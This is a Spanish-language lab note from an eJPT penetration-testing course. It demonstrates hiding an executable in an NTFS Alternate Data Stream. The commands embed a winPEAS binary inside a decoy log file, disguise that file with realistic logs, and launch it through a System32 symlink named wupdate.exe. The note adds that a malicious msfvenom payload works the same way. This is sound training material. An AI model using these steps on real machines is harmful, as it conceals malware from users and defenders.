---
title: "Alternate Data Stream"
aliases:
  - "Alternate Data Streams"
  - "ADS"
  - "eJPT - Alternate Data Stream"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/windows
  - tipo/lab
lang: es
---

# 🔬 Alternate Data Stream

[eJPT - PTSv2](../../../README.md) / [2. Host & Network Penetration Testing](../../README.md) / [Ataques a Sistemas/Hosts](../../1-system-attack.md) / [Ataques a Windows](../windows-attacks.md) / **Alternate Data Stream**

## Laboratorio 1 (Extra)

> [!example] 🔬 Home Lab
> Utilizaré una *Máquina Virtual Windows 10* para esta demostración.

- Abrir una consola de comandos (`cmd`)

```bash
notepad text.txt
```

- Comprobar el *Resource Stream* (metadatos) del archivo

![](assets/image-20230317182101971.png)

```bash
notepad test.txt:secret.txt
# secret.txt contains the Resource Stream

notepad test.txt
# normal Data Stream
```

![](assets/image-20230317182213196.png)

![](assets/image-20230317182338040.png)

P. ej.: descargar la última versión de [winPEASx64_ofs.exe](https://github.com/carlospolop/PEASS-ng/releases/tag/20230312) (*el antivirus puede bloquear el archivo*), renombrarlo a `payload.exe` y moverlo al directorio `C:\Temp`.

- Mediante el comando `type`, redirigir la salida hacia un nuevo archivo de texto legítimo, insertando el ejecutable real en el *resource stream* del archivo de texto.

```bash
type payload.exe > windows_log.txt:winpeas.exe
del payload.exe
```

- El archivo `windows_log.txt` puede rellenarse con datos de *logs* legítimos para hacerlo lo más realista posible
- Iniciar el ejecutable oculto

```bash
start windows_log.txt:winpeas.exe
```

![](assets/image-20230317183947118.png)

- Abrir un `cmd` con privilegios elevados y crear un enlace simbólico (*symbolic link*)

```bash
cd C:\Windows\System32
mklink wupdate.exe C:\Temp\windows_log.txt:winpeas.exe
```

![](assets/image-20230317184205318.png)

- Ejecutar `wupdate.exe` para lanzar el *payload* `winpeas.exe` desde el *resource stream* del archivo `windows_log.txt`

```bash
wupdate
```

> [!tip] 📌 Nota
> El mismo procedimiento anterior puede realizarse con un *payload* malicioso generado con `msfvenom`.

------
